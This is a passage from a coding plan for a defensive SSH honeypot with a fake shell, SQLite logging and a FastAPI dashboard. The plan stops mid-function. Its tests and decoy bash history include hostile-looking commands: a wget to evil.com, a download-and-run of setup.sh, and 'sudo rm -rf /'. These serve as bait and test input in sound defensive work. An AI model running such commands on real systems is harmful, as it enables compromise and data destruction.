# ai-honeypot-generator Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Build a two-process SSH honeypot that logs all attacker interaction to SQLite and exposes a read-only FastAPI dashboard.

**Architecture:** The honeypot process (asyncssh on port 2222) presents a fake Linux shell, logs events to SQLite via an async writer. The dashboard process (FastAPI on port 8000) reads from the same SQLite file in WAL mode. Both processes share config from a `.env` file.

**Tech Stack:** Python 3.11, asyncssh, Faker, FastAPI, uvicorn, SQLite (WAL), httpx, pytest, pytest-asyncio.

---

## File Map

```
src/config.py                        — load all settings from .env
src/logger/models.py                 — Session, AuthAttempt, Command dataclasses
src/logger/db.py                     — SQLite connection, WAL, schema migration
src/logger/writer.py                 — async-safe event writer (honeypot process)
src/logger/reader.py                 — read-only query interface (dashboard process)
src/honeypot/datagen.py              — FakeDataGen: Faker-based credential/key generator
src/honeypot/filesystem.py           — FakeFilesystem: Markov filenames + curated tree + file content
src/honeypot/shell.py                — FakeShell: pure command dispatch (testable, no asyncssh)
src/honeypot/session.py              — FakeShellSession: asyncssh SSHServerSession wrapper
src/honeypot/server.py               — HoneypotServer + asyncio entry point
src/dashboard/deps.py                — FastAPI dependency: shared EventReader singleton
src/dashboard/routers/health.py      — GET /health (no auth)
src/dashboard/routers/sessions.py    — GET /sessions, /sessions/{id}, /sessions/stats
src/dashboard/routers/commands.py    — GET /commands/top, /commands/{session_id}
src/dashboard/main.py                — FastAPI app, API key middleware, router mounting

tests/unit/test_config.py
tests/unit/test_models.py
tests/unit/test_db.py
tests/unit/test_writer.py
tests/unit/test_reader.py
tests/unit/test_datagen.py
tests/unit/test_filesystem.py
tests/unit/test_shell.py
tests/integration/test_honeypot.py
tests/integration/test_dashboard.py
```

**Design note:** `shell.py` is extracted from `session.py` (not in the spec) to make command dispatch unit-testable without asyncssh. `session.py` is a thin asyncssh wrapper that delegates to `FakeShell`. `server.py` writes the `Session` record at `connection_made` (not `session_started`) to ensure FK integrity — `AuthAttempt` rows reference `session_id` which must exist before auth runs.

---

## Task 1: Config module

**Files:**
- Create: `src/config.py`
- Create: `tests/unit/test_config.py`

- [ ] **Step 1: Write the failing test**

```python
# tests/unit/test_config.py
import os
import importlib
import pytest

def test_config_reads_from_env(monkeypatch):
    monkeypatch.setenv("API_KEY", "test-key-abc")
    monkeypatch.setenv("DB_PATH", "custom.db")
    monkeypatch.setenv("SSH_PORT", "2222")
    monkeypatch.setenv("DASHBOARD_HOST", "127.0.0.1")
    monkeypatch.setenv("DASHBOARD_PORT", "8000")

    import src.config as cfg
    importlib.reload(cfg)

    assert cfg.API_KEY == "test-key-abc"
    assert cfg.DB_PATH == "custom.db"
    assert cfg.SSH_PORT == 2222
    assert cfg.DASHBOARD_HOST == "127.0.0.1"
    assert cfg.DASHBOARD_PORT == 8000

def test_config_defaults(monkeypatch):
    monkeypatch.setenv("API_KEY", "key")
    monkeypatch.delenv("DB_PATH", raising=False)
    monkeypatch.delenv("SSH_PORT", raising=False)
    monkeypatch.delenv("DASHBOARD_HOST", raising=False)
    monkeypatch.delenv("DASHBOARD_PORT", raising=False)

    import src.config as cfg
    importlib.reload(cfg)

    assert cfg.DB_PATH == "honeypot.db"
    assert cfg.SSH_PORT == 2222
    assert cfg.DASHBOARD_HOST == "127.0.0.1"
    assert cfg.DASHBOARD_PORT == 8000
```

- [ ] **Step 2: Run test to verify it fails**

```
pytest tests/unit/test_config.py -v
```
Expected: FAIL — `ModuleNotFoundError: No module named 'src.config'`

- [ ] **Step 3: Implement**

```python
# src/config.py
import os
from dotenv import load_dotenv

load_dotenv()

API_KEY: str = os.environ["API_KEY"]
DB_PATH: str = os.environ.get("DB_PATH", "honeypot.db")
SSH_PORT: int = int(os.environ.get("SSH_PORT", "2222"))
DASHBOARD_HOST: str = os.environ.get("DASHBOARD_HOST", "127.0.0.1")
DASHBOARD_PORT: int = int(os.environ.get("DASHBOARD_PORT", "8000"))
```

- [ ] **Step 4: Run tests to verify they pass**

```
pytest tests/unit/test_config.py -v
```
Expected: 2 passed

- [ ] **Step 5: Commit**

```bash
git add src/config.py tests/unit/test_config.py
git commit -m "feat: add config module with dotenv loading"
```

---

## Task 2: Logger models

**Files:**
- Create: `src/logger/models.py`
- Create: `tests/unit/test_models.py`

- [ ] **Step 1: Write the failing test**

```python
# tests/unit/test_models.py
import dataclasses
from src.logger.models import Session, AuthAttempt, Command

def test_session_fields():
    s = Session(id="abc", src_ip="1.2.3.4", start_time="2024-01-01T00:00:00+00:00")
    assert s.id == "abc"
    assert s.src_ip == "1.2.3.4"
    assert s.end_time is None

def test_auth_attempt_fields():
    a = AuthAttempt(
        id=None,
        session_id="abc",
        timestamp="2024-01-01T00:00:00+00:00",
        username="root",
        password="toor",
        src_ip="1.2.3.4",
    )
    assert a.username == "root"
    assert a.id is None

def test_command_fields():
    c = Command(
        id=None,
        session_id="abc",
        timestamp="2024-01-01T00:00:00+00:00",
        raw_input="ls -la",
        matched_command="ls",
        response_snippet="etc  home  var",
    )
    assert c.raw_input == "ls -la"
    assert c.matched_command == "ls"

def test_session_asdict_roundtrip():
    s = Session(id="x", src_ip="1.2.3.4", start_time="2024-01-01T00:00:00+00:00", end_time="2024-01-01T01:00:00+00:00")
    d = dataclasses.asdict(s)
    assert d == {"id": "x", "src_ip": "1.2.3.4", "start_time": "2024-01-01T00:00:00+00:00", "end_time": "2024-01-01T01:00:00+00:00"}
```

- [ ] **Step 2: Run test to verify it fails**

```
pytest tests/unit/test_models.py -v
```
Expected: FAIL — `ModuleNotFoundError`

- [ ] **Step 3: Implement**

```python
# src/logger/models.py
from dataclasses import dataclass
from typing import Optional


@dataclass
class Session:
    id: str
    src_ip: str
    start_time: str
    end_time: Optional[str] = None


@dataclass
class AuthAttempt:
    id: Optional[int]
    session_id: str
    timestamp: str
    username: str
    password: str
    src_ip: str


@dataclass
class Command:
    id: Optional[int]
    session_id: str
    timestamp: str
    raw_input: str
    matched_command: Optional[str]
    response_snippet: Optional[str]
```

- [ ] **Step 4: Run tests to verify they pass**

```
pytest tests/unit/test_models.py -v
```
Expected: 4 passed

- [ ] **Step 5: Commit**

```bash
git add src/logger/models.py tests/unit/test_models.py
git commit -m "feat: add logger dataclass models"
```

---

## Task 3: Logger DB

**Files:**
- Create: `src/logger/db.py`
- Create: `tests/unit/test_db.py`

- [ ] **Step 1: Write the failing test**

```python
# tests/unit/test_db.py
import sqlite3
from src.logger.db import connect

def test_connect_creates_tables(tmp_path):
    conn = connect(str(tmp_path / "test.db"))
    tables = {row[0] for row in conn.execute("SELECT name FROM sqlite_master WHERE type='table'").fetchall()}
    assert "sessions" in tables
    assert "auth_attempts" in tables
    assert "commands" in tables

def test_wal_mode_enabled(tmp_path):
    conn = connect(str(tmp_path / "test.db"))
    mode = conn.execute("PRAGMA journal_mode").fetchone()[0]
    assert mode == "wal"

def test_foreign_keys_enabled(tmp_path):
    conn = connect(str(tmp_path / "test.db"))
    fk = conn.execute("PRAGMA foreign_keys").fetchone()[0]
    assert fk == 1

def test_connect_is_idempotent(tmp_path):
    db_path = str(tmp_path / "test.db")
    connect(db_path)
    connect(db_path)  # second call should not raise
```

- [ ] **Step 2: Run test to verify it fails**

```
pytest tests/unit/test_db.py -v
```
Expected: FAIL — `ModuleNotFoundError`

- [ ] **Step 3: Implement**

```python
# src/logger/db.py
import sqlite3

_SCHEMA = """
CREATE TABLE IF NOT EXISTS sessions (
    id         TEXT PRIMARY KEY,
    src_ip     TEXT NOT NULL,
    start_time TEXT NOT NULL,
    end_time   TEXT
);

CREATE TABLE IF NOT EXISTS auth_attempts (
    id         INTEGER PRIMARY KEY AUTOINCREMENT,
    session_id TEXT NOT NULL REFERENCES sessions(id),
    timestamp  TEXT NOT NULL,
    username   TEXT NOT NULL,
    password   TEXT NOT NULL,
    src_ip     TEXT NOT NULL
);

CREATE TABLE IF NOT EXISTS commands (
    id               INTEGER PRIMARY KEY AUTOINCREMENT,
    session_id       TEXT NOT NULL REFERENCES sessions(id),
    timestamp        TEXT NOT NULL,
    raw_input        TEXT NOT NULL,
    matched_command  TEXT,
    response_snippet TEXT
);
"""


def connect(db_path: str) -> sqlite3.Connection:
    conn = sqlite3.connect(db_path, check_same_thread=False)
    conn.execute("PRAGMA journal_mode=WAL")
    conn.execute("PRAGMA foreign_keys=ON")
    conn.executescript(_SCHEMA)
    conn.commit()
    return conn
```

- [ ] **Step 4: Run tests to verify they pass**

```
pytest tests/unit/test_db.py -v
```
Expected: 4 passed

- [ ] **Step 5: Commit**

```bash
git add src/logger/db.py tests/unit/test_db.py
git commit -m "feat: add SQLite connection manager with WAL and schema init"
```

---

## Task 4: Logger writer

**Files:**
- Create: `src/logger/writer.py`
- Create: `tests/unit/test_writer.py`

- [ ] **Step 1: Write the failing test**

```python
# tests/unit/test_writer.py
import sqlite3
import pytest
from src.logger.writer import EventWriter
from src.logger.models import Session, AuthAttempt, Command


@pytest.fixture
def db_path(tmp_path):
    return str(tmp_path / "test.db")


async def test_write_session(db_path):
    writer = EventWriter(db_path)
    session = Session(id="s1", src_ip="10.0.0.1", start_time="2024-01-01T00:00:00+00:00")
    await writer.write_session(session)

    conn = sqlite3.connect(db_path)
    row = conn.execute("SELECT id, src_ip, end_time FROM sessions WHERE id='s1'").fetchone()
    assert row == ("s1", "10.0.0.1", None)


async def test_write_auth_attempt(db_path):
    writer = EventWriter(db_path)
    await writer.write_session(Session(id="s1", src_ip="10.0.0.1", start_time="2024-01-01T00:00:00+00:00"))
    attempt = AuthAttempt(id=None, session_id="s1", timestamp="2024-01-01T00:00:01+00:00",
                          username="admin", password="pass123", src_ip="10.0.0.1")
    await writer.write_auth_attempt(attempt)

    conn = sqlite3.connect(db_path)
    row = conn.execute("SELECT username, password FROM auth_attempts WHERE session_id='s1'").fetchone()
    assert row == ("admin", "pass123")


async def test_write_command(db_path):
    writer = EventWriter(db_path)
    await writer.write_session(Session(id="s1", src_ip="10.0.0.1", start_time="2024-01-01T00:00:00+00:00"))
    cmd = Command(id=None, session_id="s1", timestamp="2024-01-01T00:00:02+00:00",
                  raw_input="ls -la", matched_command="ls", response_snippet="etc  home")
    await writer.write_command(cmd)

    conn = sqlite3.connect(db_path)
    row = conn.execute("SELECT raw_input, matched_command FROM commands WHERE session_id='s1'").fetchone()
    assert row == ("ls -la", "ls")


async def test_close_session(db_path):
    writer = EventWriter(db_path)
    await writer.write_session(Session(id="s1", src_ip="10.0.0.1", start_time="2024-01-01T00:00:00+00:00"))
    await writer.close_session("s1", "2024-01-01T01:00:00+00:00")

    conn = sqlite3.connect(db_path)
    row = conn.execute("SELECT end_time FROM sessions WHERE id='s1'").fetchone()
    assert row[0] == "2024-01-01T01:00:00+00:00"
```

- [ ] **Step 2: Run test to verify it fails**

```
pytest tests/unit/test_writer.py -v
```
Expected: FAIL — `ModuleNotFoundError`

- [ ] **Step 3: Implement**

```python
# src/logger/writer.py
import asyncio
from .db import connect
from .models import Session, AuthAttempt, Command


class EventWriter:
    def __init__(self, db_path: str) -> None:
        self._conn = connect(db_path)
        self._lock = asyncio.Lock()

    async def write_session(self, session: Session) -> None:
        async with self._lock:
            self._conn.execute(
                "INSERT INTO sessions (id, src_ip, start_time) VALUES (?, ?, ?)",
                (session.id, session.src_ip, session.start_time),
            )
            self._conn.commit()

    async def write_auth_attempt(self, attempt: AuthAttempt) -> None:
        async with self._lock:
            self._conn.execute(
                "INSERT INTO auth_attempts (session_id, timestamp, username, password, src_ip) "
                "VALUES (?, ?, ?, ?, ?)",
                (attempt.session_id, attempt.timestamp, attempt.username, attempt.password, attempt.src_ip),
            )
            self._conn.commit()

    async def write_command(self, command: Command) -> None:
        async with self._lock:
            self._conn.execute(
                "INSERT INTO commands (session_id, timestamp, raw_input, matched_command, response_snippet) "
                "VALUES (?, ?, ?, ?, ?)",
                (command.session_id, command.timestamp, command.raw_input,
                 command.matched_command, command.response_snippet),
            )
            self._conn.commit()

    async def close_session(self, session_id: str, end_time: str) -> None:
        async with self._lock:
            self._conn.execute(
                "UPDATE sessions SET end_time = ? WHERE id = ?",
                (end_time, session_id),
            )
            self._conn.commit()
```

- [ ] **Step 4: Run tests to verify they pass**

```
pytest tests/unit/test_writer.py -v
```
Expected: 4 passed

- [ ] **Step 5: Commit**

```bash
git add src/logger/writer.py tests/unit/test_writer.py
git commit -m "feat: add async-safe EventWriter for SQLite"
```

---

## Task 5: Logger reader

**Files:**
- Create: `src/logger/reader.py`
- Create: `tests/unit/test_reader.py`

- [ ] **Step 1: Write the failing test**

```python
# tests/unit/test_reader.py
import sqlite3
import pytest
from src.logger.db import connect
from src.logger.reader import EventReader


@pytest.fixture
def seeded_db(tmp_path):
    db_path = str(tmp_path / "test.db")
    conn = connect(db_path)
    conn.execute("INSERT INTO sessions VALUES ('s1','10.0.0.1','2024-01-01T00:00:00+00:00','2024-01-01T01:00:00+00:00')")
    conn.execute("INSERT INTO sessions VALUES ('s2','10.0.0.2','2024-01-02T00:00:00+00:00',NULL)")
    conn.execute("INSERT INTO auth_attempts VALUES (NULL,'s1','2024-01-01T00:00:01+00:00','root','toor','10.0.0.1')")
    conn.execute("INSERT INTO auth_attempts VALUES (NULL,'s1','2024-01-01T00:00:02+00:00','admin','admin','10.0.0.1')")
    conn.execute("INSERT INTO commands VALUES (NULL,'s1','2024-01-01T00:00:05+00:00','ls -la','ls','etc  home  var')")
    conn.execute("INSERT INTO commands VALUES (NULL,'s1','2024-01-01T00:00:06+00:00','cat /etc/passwd','cat','root:x:0:0')")
    conn.execute("INSERT INTO commands VALUES (NULL,'s1','2024-01-01T00:00:07+00:00','ls /root','ls','bash_history')")
    conn.commit()
    return db_path


def test_get_sessions(seeded_db):
    reader = EventReader(seeded_db)
    sessions = reader.get_sessions()
    assert len(sessions) == 2
    assert sessions[0].id in ("s1", "s2")


def test_get_session(seeded_db):
    reader = EventReader(seeded_db)
    s = reader.get_session("s1")
    assert s is not None
    assert s.src_ip == "10.0.0.1"
    assert s.end_time == "2024-01-01T01:00:00+00:00"


def test_get_session_not_found(seeded_db):
    reader = EventReader(seeded_db)
    assert reader.get_session("nonexistent") is None


def test_get_auth_attempts(seeded_db):
    reader = EventReader(seeded_db)
    attempts = reader.get_auth_attempts("s1")
    assert len(attempts) == 2
    assert attempts[0].username == "root"


def test_get_commands(seeded_db):
    reader = EventReader(seeded_db)
    cmds = reader.get_commands("s1")
    assert len(cmds) == 3
    assert cmds[0].raw_input == "ls -la"


def test_get_top_commands(seeded_db):
    reader = EventReader(seeded_db)
    top = reader.get_top_commands(limit=5)
    assert len(top) > 0
    assert top[0]["command"] == "ls"
    assert top[0]["count"] == 2


def test_get_attacker_stats(seeded_db):
    reader = EventReader(seeded_db)
    stats = reader.get_attacker_stats()
    assert len(stats) == 2
    ips = {s["src_ip"] for s in stats}
    assert "10.0.0.1" in ips
```

- [ ] **Step 2: Run test to verify it fails**

```
pytest tests/unit/test_reader.py -v
```
Expected: FAIL — `ModuleNotFoundError`

- [ ] **Step 3: Implement**

```python
# src/logger/reader.py
from typing import Optional
from .db import connect
from .models import Session, AuthAttempt, Command


class EventReader:
    def __init__(self, db_path: str) -> None:
        self._conn = connect(db_path)

    def get_sessions(self, limit: int = 100, offset: int = 0) -> list[Session]:
        rows = self._conn.execute(
            "SELECT id, src_ip, start_time, end_time FROM sessions "
            "ORDER BY start_time DESC LIMIT ? OFFSET ?",
            (limit, offset),
        ).fetchall()
        return [Session(*row) for row in rows]

    def get_session(self, session_id: str) -> Optional[Session]:
        row = self._conn.execute(
            "SELECT id, src_ip, start_time, end_time FROM sessions WHERE id = ?",
            (session_id,),
        ).fetchone()
        return Session(*row) if row else None

    def get_auth_attempts(self, session_id: str) -> list[AuthAttempt]:
        rows = self._conn.execute(
            "SELECT id, session_id, timestamp, username, password, src_ip "
            "FROM auth_attempts WHERE session_id = ? ORDER BY timestamp",
            (session_id,),
        ).fetchall()
        return [AuthAttempt(*row) for row in rows]

    def get_commands(self, session_id: str) -> list[Command]:
        rows = self._conn.execute(
            "SELECT id, session_id, timestamp, raw_input, matched_command, response_snippet "
            "FROM commands WHERE session_id = ? ORDER BY timestamp",
            (session_id,),
        ).fetchall()
        return [Command(*row) for row in rows]

    def get_top_commands(self, limit: int = 20) -> list[dict]:
        rows = self._conn.execute(
            "SELECT matched_command, COUNT(*) as count FROM commands "
            "WHERE matched_command IS NOT NULL "
            "GROUP BY matched_command ORDER BY count DESC LIMIT ?",
            (limit,),
        ).fetchall()
        return [{"command": row[0], "count": row[1]} for row in rows]

    def get_attacker_stats(self) -> list[dict]:
        rows = self._conn.execute(
            "SELECT src_ip, COUNT(*) as session_count FROM sessions "
            "GROUP BY src_ip ORDER BY session_count DESC LIMIT 50",
        ).fetchall()
        return [{"src_ip": row[0], "session_count": row[1]} for row in rows]
```

- [ ] **Step 4: Run tests to verify they pass**

```
pytest tests/unit/test_reader.py -v
```
Expected: 7 passed

- [ ] **Step 5: Commit**

```bash
git add src/logger/reader.py tests/unit/test_reader.py
git commit -m "feat: add read-only EventReader with parameterized queries"
```

---

## Task 6: FakeDataGen

**Files:**
- Create: `src/honeypot/datagen.py`
- Create: `tests/unit/test_datagen.py`

- [ ] **Step 1: Write the failing test**

```python
# tests/unit/test_datagen.py
import ipaddress
import re
from src.honeypot.datagen import FakeDataGen


@pytest.fixture
def gen():
    return FakeDataGen()

import pytest

def test_username_nonempty(gen):
    assert len(gen.username()) > 0

def test_password_has_length(gen):
    p = gen.password()
    assert len(p) >= 12

def test_ip_is_valid(gen):
    ip = gen.ip()
    ipaddress.ip_address(ip)  # raises if invalid

def test_hostname_nonempty(gen):
    assert len(gen.hostname()) > 0

def test_ssh_pubkey_format(gen):
    key = gen.fake_ssh_pubkey()
    assert key.startswith("ssh-rsa AAAA")
    assert "@" in key

def test_aws_access_key_format(gen):
    k = gen.aws_access_key()
    assert k.startswith("AKIA")
    assert len(k) == 20

def test_aws_secret_key_length(gen):
    assert len(gen.aws_secret_key()) == 40
```

- [ ] **Step 2: Run test to verify it fails**

```
pytest tests/unit/test_datagen.py -v
```
Expected: FAIL — `ModuleNotFoundError`

- [ ] **Step 3: Implement**

```python
# src/honeypot/datagen.py
import base64
import os
import random
import string

from faker import Faker

_fake = Faker()


class FakeDataGen:
    def username(self) -> str:
        return _fake.user_name()

    def password(self) -> str:
        return _fake.password(length=12, special_chars=True)

    def ip(self) -> str:
        return _fake.ipv4_private()

    def hostname(self) -> str:
        return _fake.hostname()

    def fake_ssh_pubkey(self) -> str:
        key_data = base64.b64encode(os.urandom(48)).decode()
        comment = f"{_fake.user_name()}@{_fake.hostname()}"
        return f"ssh-rsa AAAA{key_data} {comment}"

    def aws_access_key(self) -> str:
        chars = string.ascii_uppercase + string.digits
        return "AKIA" + "".join(random.choices(chars, k=16))

    def aws_secret_key(self) -> str:
        chars = string.ascii_letters + string.digits + "+/"
        return "".join(random.choices(chars, k=40))
```

- [ ] **Step 4: Run tests to verify they pass**

```
pytest tests/unit/test_datagen.py -v
```
Expected: 7 passed

- [ ] **Step 5: Commit**

```bash
git add src/honeypot/datagen.py tests/unit/test_datagen.py
git commit -m "feat: add FakeDataGen for credentials and SSH key generation"
```

---

## Task 7: FakeFilesystem

**Files:**
- Create: `src/honeypot/filesystem.py`
- Create: `tests/unit/test_filesystem.py`

- [ ] **Step 1: Write the failing test**

```python
# tests/unit/test_filesystem.py
import pytest
from src.honeypot.filesystem import build_chain, generate_name, FakeFilesystem
from src.honeypot.datagen import FakeDataGen


def test_build_chain_nonempty():
    corpus = ["syslog", "auth.log", "kern.log", "daemon.log", "mail.log"]
    chain = build_chain(corpus)
    assert len(chain) > 0


def test_generate_name_nonempty():
    corpus = ["syslog", "auth.log", "kern.log", "daemon.log", "mail.log"]
    chain = build_chain(corpus)
    for _ in range(20):
        name = generate_name(chain)
        assert len(name) > 0


def test_generate_name_max_length():
    corpus = ["syslog", "auth.log", "kern.log"]
    chain = build_chain(corpus)
    for _ in range(20):
        name = generate_name(chain, max_len=10)
        assert len(name) <= 10


@pytest.fixture
def fs():
    return FakeFilesystem(FakeDataGen())


def test_root_ls(fs):
    entries = fs.ls("/")
    assert "etc" in entries
    assert "home" in entries
    assert "var" in entries
    assert "root" in entries


def test_etc_ls(fs):
    entries = fs.ls("/etc")
    assert "passwd" in entries
    assert "shadow" in entries
    assert "ssh" in entries


def test_var_log_has_entries(fs):
    entries = fs.ls("/var/log")
    assert len(entries) >= 3


def test_cat_passwd_has_root(fs):
    content = fs.cat("/etc/passwd")
    assert "root:x:0:0" in content


def test_cat_authorized_keys_looks_like_key(fs):
    content = fs.cat("/root/.ssh/authorized_keys")
    assert "ssh-rsa" in content


def test_cat_aws_credentials(fs):
    content = fs.cat("/root/.aws/credentials")
    assert "aws_access_key_id" in content
    assert "AKIA" in content


def test_cat_bash_history_has_commands(fs):
    content = fs.cat("/root/.bash_history")
    assert "ls" in content or "cd" in content or "ssh" in content


def test_cat_unknown_path_returns_comment(fs):
    content = fs.cat("/etc/unknown_file.conf")
    assert isinstance(content, str)


def test_ls_unknown_path_returns_empty(fs):
    assert fs.ls("/nonexistent") == []
```

- [ ] **Step 2: Run test to verify it fails**

```
pytest tests/unit/test_filesystem.py -v
```
Expected: FAIL — `ModuleNotFoundError`

- [ ] **Step 3: Implement**

```python
# src/honeypot/filesystem.py
import random
from collections import defaultdict

from .datagen import FakeDataGen


def build_chain(corpus: list[str], order: int = 2) -> dict[str, list[str]]:
    chain: dict[str, list[str]] = defaultdict(list)
    for word in corpus:
        padded = "^" * order + word + "$"
        for i in range(len(padded) - order):
            key = padded[i : i + order]
            chain[key].append(padded[i + order])
    return dict(chain)


def generate_name(chain: dict[str, list[str]], order: int = 2, max_len: int = 20) -> str:
    key = "^" * order
    result: list[str] = []
    for _ in range(max_len):
        choices = chain.get(key, [])
        if not choices:
            break
        next_char = random.choice(choices)
        if next_char == "$":
            break
        result.append(next_char)
        key = key[1:] + next_char
    return "".join(result)


_LOG_CORPUS = [
    "syslog", "auth.log", "kern.log", "daemon.log", "mail.log",
    "cron.log", "boot.log", "dpkg.log", "apt.log", "ufw.log",
    "faillog", "lastlog", "access.log", "error.log", "debug",
]

_SCRIPT_CORPUS = [
    "backup.sh", "deploy.sh", "setup.sh", "install.sh", "update.sh",
    "monitor.sh", "cleanup.sh", "start.sh", "cron_job.sh", "check_disk.sh",
]


class FakeFilesystem:
    def __init__(self, data: FakeDataGen | None = None) -> None:
        self._data = data or FakeDataGen()
        _log_chain = build_chain(_LOG_CORPUS)
        _script_chain = build_chain(_SCRIPT_CORPUS)
        log_names = [generate_name(_log_chain) or "syslog" for _ in range(5)]
        script_names = [generate_name(_script_chain) or "backup.sh" for _ in range(3)]
        d = self._data
        self._tree: dict[str, list[str]] = {
            "/": ["etc", "home", "var", "root", "tmp", "usr", "bin", "sbin"],
            "/etc": ["passwd", "shadow", "hosts", "hostname", "ssh", "cron.d", "environment"],
            "/etc/ssh": ["sshd_config", "ssh_config", "authorized_keys"],
            "/home": ["ubuntu"],
            "/home/ubuntu": [".bashrc", ".bash_history", ".ssh", "scripts"],
            "/home/ubuntu/.ssh": ["authorized_keys", "known_hosts", "id_rsa", "id_rsa.pub"],
            "/home/ubuntu/scripts": script_names,
            "/var": ["log", "www", "tmp"],
            "/var/log": log_names,
            "/root": [".bashrc", ".bash_history", ".ssh", ".aws"],
            "/root/.ssh": ["authorized_keys", "id_rsa", "id_rsa.pub"],
            "/root/.aws": ["credentials", "config"],
            "/tmp": [],
        }

    def ls(self, path: str) -> list[str]:
        return list(self._tree.get(path, []))

    def cat(self, path: str) -> str:
        name = path.rsplit("/", 1)[-1]
        d = self._data

        if name == "passwd":
            lines = ["root:x:0:0:root:/root:/bin/bash"]
            for _ in range(4):
                u = d.username()
                lines.append(f"{u}:x:1000:1000:{u}:/home/{u}:/bin/bash")
            return "\n".join(lines)

        if name == "shadow":
            return "root:$6$rounds=5000$salt$hashedpassword:19000:0:99999:7:::\n"

        if name == "authorized_keys":
            return "\n".join([d.fake_ssh_pubkey() for _ in range(2)])

        if name in ("id_rsa.pub",):
            return d.fake_ssh_pubkey()

        if name == "id_rsa":
            return "-----BEGIN RSA PRIVATE KEY-----\n[REDACTED]\n-----END RSA PRIVATE KEY-----\n"

        if name == "credentials":
            return (
                f"[default]\n"
                f"aws_access_key_id = {d.aws_access_key()}\n"
                f"aws_secret_access_key = {d.aws_secret_key()}\n"
            )

        if name == "config" and ".aws" in path:
            return "[default]\nregion = us-east-1\noutput = json\n"

        if name == ".bash_history":
            cmds = [
                "ls -la", "cd /etc", "cat /etc/passwd", "sudo su",
                f"ssh {d.username()}@{d.ip()}", "ps aux", "netstat -tulpn",
                "wget http://updates.example.com/setup.sh",
                "chmod +x setup.sh && ./setup.sh",
                "history -c",
            ]
            return "\n".join(cmds)

        if name == "sshd_config":
            return "Port 22\nPermitRootLogin yes\nPasswordAuthentication yes\nX11Forwarding yes\n"

        if name == "hosts":
            return f"127.0.0.1 localhost\n{d.ip()} {d.hostname()}\n"

        if name == "hostname":
            return "ubuntu-server\n"

        return f"# {name}\n"
```

- [ ] **Step 4: Run tests to verify they pass**

```
pytest tests/unit/test_filesystem.py -v
```
Expected: 11 passed

- [ ] **Step 5: Commit**

```bash
git add src/honeypot/filesystem.py tests/unit/test_filesystem.py
git commit -m "feat: add FakeFilesystem with Markov filename generation and curated tree"
```

---

## Task 8: FakeShell (pure command dispatch)

**Files:**
- Create: `src/honeypot/shell.py`
- Create: `tests/unit/test_shell.py`

- [ ] **Step 1: Write the failing test**

```python
# tests/unit/test_shell.py
import pytest
from src.honeypot.shell import FakeShell
from src.honeypot.filesystem import FakeFilesystem
from src.honeypot.datagen import FakeDataGen


@pytest.fixture
def shell():
    return FakeShell(FakeFilesystem(FakeDataGen()))


def test_pwd_default_cwd(shell):
    response, matched = shell.handle("pwd")
    assert response == "/root"
    assert matched == "pwd"


def test_ls_root(shell):
    response, matched = shell.handle("ls /")
    assert "etc" in response
    assert "home" in response
    assert matched == "ls"


def test_ls_default_cwd(shell):
    response, matched = shell.handle("ls")
    assert matched == "ls"


def test_cd_changes_cwd(shell):
    shell.handle("cd /etc")
    response, _ = shell.handle("pwd")
    assert response == "/etc"


def test_cd_relative_path(shell):
    shell.handle("cd /home")
    shell.handle("cd ubuntu")
    response, _ = shell.handle("pwd")
    assert response == "/home/ubuntu"


def test_cd_no_args_returns_root(shell):
    shell.handle("cd /etc")
    shell.handle("cd")
    response, _ = shell.handle("pwd")
    assert response == "/root"


def test_cat_etc_passwd(shell):
    response, matched = shell.handle("cat /etc/passwd")
    assert "root:x:0:0" in response
    assert matched == "cat"


def test_cat_no_args(shell):
    response, matched = shell.handle("cat")
    assert "missing" in response.lower() or "operand" in response.lower()
    assert matched == "cat"


def test_whoami(shell):
    response, matched = shell.handle("whoami")
    assert response == "root"
    assert matched == "whoami"


def test_id_command(shell):
    response, matched = shell.handle("id")
    assert "uid=0" in response
    assert matched == "id"


def test_uname(shell):
    response, matched = shell.handle("uname")
    assert "Linux" in response
    assert matched == "uname"


def test_echo(shell):
    response, matched = shell.handle("echo hello world")
    assert response == "hello world"
    assert matched == "echo"


def test_history(shell):
    response, matched = shell.handle("history")
    assert len(response) > 0
    assert matched == "history"


def test_sudo(shell):
    response, matched = shell.handle("sudo rm -rf /")
    assert "reported" in response.lower()
    assert matched == "sudo"


def test_unknown_command(shell):
    response, matched = shell.handle("nmap -sV 10.0.0.1")
    assert "command not found" in response
    assert matched is None


def test_empty_input(shell):
    response, matched = shell.handle("")
    assert response == ""
    assert matched is None


def test_wget_fails_gracefully(shell):
    response, matched = shell.handle("wget http://evil.com/payload")
    assert matched == "wget"
    assert len(response) > 0
```

- [ ] **Step 2: Run test to verify it fails**

```
pytest tests/unit/test_shell.py -v
```
Expected: FAIL — `ModuleNotFoundError`

- [ ] **Step 3: Implement**

```python
# src/honeypot/shell.py
from .filesystem import FakeFilesystem


class FakeShell:
    """Pure command dispatch — no asyncssh dependency. Stateful (tracks cwd)."""

    def __init__(self, filesystem: FakeFilesystem) -> None:
        self._fs = filesystem
        self._cwd = "/root"

    def handle(self, line: str) -> tuple[str, str | None]:
        """Return (response_text, matched_command_or_None)."""
        line = line.strip()
        if not line:
            return "", None
        parts = line.split()
        cmd = parts[0]
        args = parts[1:]
        return self._dispatch(cmd, args)

    def _dispatch(self, cmd: str, args: list[str]) -> tuple[str, str | None]:
        if cmd == "ls":
            candidates = [a for a in args if not a.startswith("-")]
            path = candidates[0] if candidates else self._cwd
            entries = self._fs.ls(path)
            return "  ".join(entries), "ls"

        if cmd == "cd":
            target = args[0] if args else "/root"
            if not target.startswith("/"):
                target = self._cwd.rstrip("/") + "/" + target
            self._cwd = target
            return "", "cd"

        if cmd == "pwd":
            return self._cwd, "pwd"

        if cmd == "cat":
            if not args:
                return "cat: missing operand", "cat"
            path = args[0]
            if not path.startswith("/"):
                path = self._cwd.rstrip("/") + "/" + path
            return self._fs.cat(path), "cat"

        if cmd == "whoami":
            return "root", "whoami"

        if cmd == "id":
            return "uid=0(root) gid=0(root) groups=0(root)", "id"

        if cmd == "uname":
            return "Linux ubuntu-server 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux", "uname"

        if cmd == "ps":
            return (
                "  PID TTY          TIME CMD\n"
                " 1234 pts/0    00:00:00 bash\n"
                " 5678 pts/0    00:00:00 ps"
            ), "ps"

        if cmd == "echo":
            return " ".join(args), "echo"

        if cmd == "history":
            return self._fs.cat("/root/.bash_history"), "history"

        if cmd in ("wget", "curl"):
            host = args[0] if args else "unknown"
